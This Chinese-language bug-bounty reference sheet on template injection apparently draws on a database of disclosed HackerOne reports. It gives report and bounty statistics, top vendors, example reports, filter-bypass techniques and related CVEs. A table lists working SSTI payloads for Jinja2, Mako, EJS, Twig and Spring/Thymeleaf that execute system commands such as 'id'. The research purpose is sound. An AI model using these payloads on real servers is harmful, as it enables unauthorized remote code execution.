# 模板注入 · HexBrain 实战情报

> 数据来源：HexBrain 本地库 `hexbrain.db`（HackerOne 公开披露快照，共 15,236 条报告、$5,039,453 赏金、1,811 条 CVE 中 1,781 条带 CISA KEV 标记）。
> 统计口径、已知脏字段与免责说明见合集根目录 [README.md](../README.md)；引用任何数字前请先用 `query_hexbrain.py` 复核。

## 同类报告规模

| 指标 | 数值 | 口径 |
|---|---|---|
| 同类公开报告 | 28 条 | 弱点字段或标题命中本技能关键词 |
| 累计赏金 | $18,560 | 同上 |
| 有赏金报告占比 | 35.7%（10 条） | 同上 |
| 单条平均赏金 | $1,856 | 仅计有赏金样本 |
| 涉及厂商 | 20 家 | 同上 |
| 上位类别报告 | 1,503 条 | RCE（1,310） + INJ（193），类别口径，仅供横向对比 |

## 上位类别弱点分布（库内无本技能的精确弱点条目，供参考）

| # | 类别 | 弱点 | 报告数 | 累计赏金 |
|---|---|---|---|---|
| 1 | RCE | Code Injection | 430 | $343,745 |
| 2 | RCE | Command Injection - Generic | 234 | $161,440 |
| 3 | INJ | CRLF Injection | 109 | $13,025 |
| 4 | INJ | Improper Input Validation | 76 | $29,382 |
| 5 | INJ | HTTP Request Smuggling | 72 | $96,565 |
| 6 | RCE | OS Command Injection | 68 | $53,087 |

## 高产出厂商（同类报告数 Top）

| # | 厂商 | 报告数 | 累计赏金 |
|---|---|---|---|
| 1 | GitHub Security Lab | 4 | $2,300 |
| 2 | GitHub | 2 | — |
| 3 | Mail.ru | 2 | $2,000 |
| 4 | Shopify | 2 | $1,000 |
| 5 | Uber | 2 | $13,000 |
| 6 | WordPress | 2 | $5 |
| 7 | Acronis | 1 | — |
| 8 | Glovo | 1 | — |

## 代表案例（同类，按赏金 Top）

| # | 报告 | 厂商 | 严重度 | 赏金 | 票数 | 标题 |
|---|---|---|---|---|---|---|
| 1 | [125980](https://hackerone.com/reports/125980) | Uber | 严重 | $10,000 | 137 | uber.com may RCE by Flask Jinja2 Template Injection |
| 2 | [125027](https://hackerone.com/reports/125027) | Uber | 高 | $3,000 | 35 | Reflected XSS on developer.uber.com via Angular template injection |
| 3 | [1928279](https://hackerone.com/reports/1928279) | GitHub Security Lab | 高 | $2,300 | 13 | [Ruby]: Server Side Template Injection |
| 4 | [536130](https://hackerone.com/reports/536130) | Mail.ru | 高 | $2,000 | 152 | Path traversal, SSTI and RCE on a MailRu acquisition |
| 5 | [217790](https://hackerone.com/reports/217790) | Shopify | 中 | $1,000 | 31 | XSS in $shop$.myshopify.com/admin/ via twine template injection in "Shopify.API.Modal.input" met |
| 6 | [1595006](https://hackerone.com/reports/1595006) | Nextcloud | 中 | $250 | 17 | Unauthenticated SSRF in 3rd party module "cerdic/csstidy" |
| 7 | [2234564](https://hackerone.com/reports/2234564) | Mars | 低 | $3 | 39 | Client Side Template Injection to Stored XSS in Image Collection |
| 8 | [250837](https://hackerone.com/reports/250837) | WordPress | 低 | $3 | 12 | Stored xss via template injection |
| 9 | [230234](https://hackerone.com/reports/230234) | WordPress | 低 | $2 | 29 | [mercantile.wordpress.org] Reflected XSS via AngularJS Template Injection |
| 10 | [1736317](https://hackerone.com/reports/1736317) | U.S. Dept Of Defense | 低 | $2 | 6 | XSS via Client Side Template Injection on www.███/News/Speeches |

## 可复用的绕过手法

| 手法 | 针对防护 | 漏洞类型 | 厂商 | 赏金 | 原始报告 |
|---|---|---|---|---|---|
| Regex Multiline SSTI Filter Bypass | Input filters and sanitisers | Remote Code Execution | Uber | $12,000 | [97229](https://hackerone.com/reports/97229) |
| Null Byte Truncation in File Extension Filter | Input filters and sanitisers | Remote Code Execution | Grab | $7,500 | [96656](https://hackerone.com/reports/96656) |

## 常见 payload 形态

| 分类 | 名称 | payload |
|---|---|---|
| SSTI | Java Spring / Thymeleaf Expression | `${T(java.lang.Runtime).getRuntime().exec('calc')}` |
| SSTI | Jinja2 / Python RCE via Popen | `{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}` |
| ssti | Jinja2 Python Code Execution RCE | `{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}` |
| ssti | Mako Template Python Execution | `<%import os%>${os.popen('id').read()}` |
| SSTI | Node.js / EJS Command Injection | `<%- global.process.mainModule.require('child_process').execSync('id') %>` |
| ssti | Spring Boot EL Injection | `${T(java.lang.Runtime).getRuntime().exec('id')}` |
| ssti | Twig PHP Arbitrary Function Invocation | `{{['id']\|filter('system')}}` |

## 关联 CVE（含 CISA KEV 在野利用标记）

| CVE | 产品 | 标题 | KEV | EPSS |
|---|---|---|---|---|
| [CVE-2019-11581](https://nvd.nist.gov/vuln/detail/CVE-2019-11581) | Jira Server and Data Center | Atlassian Jira Server and Data Center Server-Side Template Injection Vulnerabili | 是 | — |
| [CVE-2019-3396](https://nvd.nist.gov/vuln/detail/CVE-2019-3396) | Confluence Server and Data Server | Atlassian Confluence Server and Data Center Server-Side Template Injection Vulne | 是 | — |
| [CVE-2020-8644](https://nvd.nist.gov/vuln/detail/CVE-2020-8644) | PlaySMS | PlaySMS Server-Side Template Injection Vulnerability | 是 | — |
| [CVE-2022-22954](https://nvd.nist.gov/vuln/detail/CVE-2022-22954) | Workspace ONE Access and Identity Manager | VMware Workspace ONE Access and Identity Manager Server-Side Template Injection  | 是 | — |
| [CVE-2023-22527](https://nvd.nist.gov/vuln/detail/CVE-2023-22527) | Confluence Data Center and Server | Atlassian Confluence Data Center and Server Template Injection Vulnerability | 是 | — |

## 使用边界与复跑方式

- 这些是**已披露、已被厂商收单**的公开案例，用于选点、构造验证思路与判断厂商在意什么，不能推断目标一定存在同类问题。

- 赏金高低反映厂商定价与资产位置（主站 vs 边缘资产），**不等于严重度**；把「高赏金」直接写成「高危」是常见的报告退单原因。

- 复跑与下钻：

```bash

python query_hexbrain.py class RCE --limit 20

python query_hexbrain.py weakness "template" --limit 20

python query_hexbrain.py cve "Template Injection" --limit 20

python query_hexbrain.py skill 13 --limit 20

```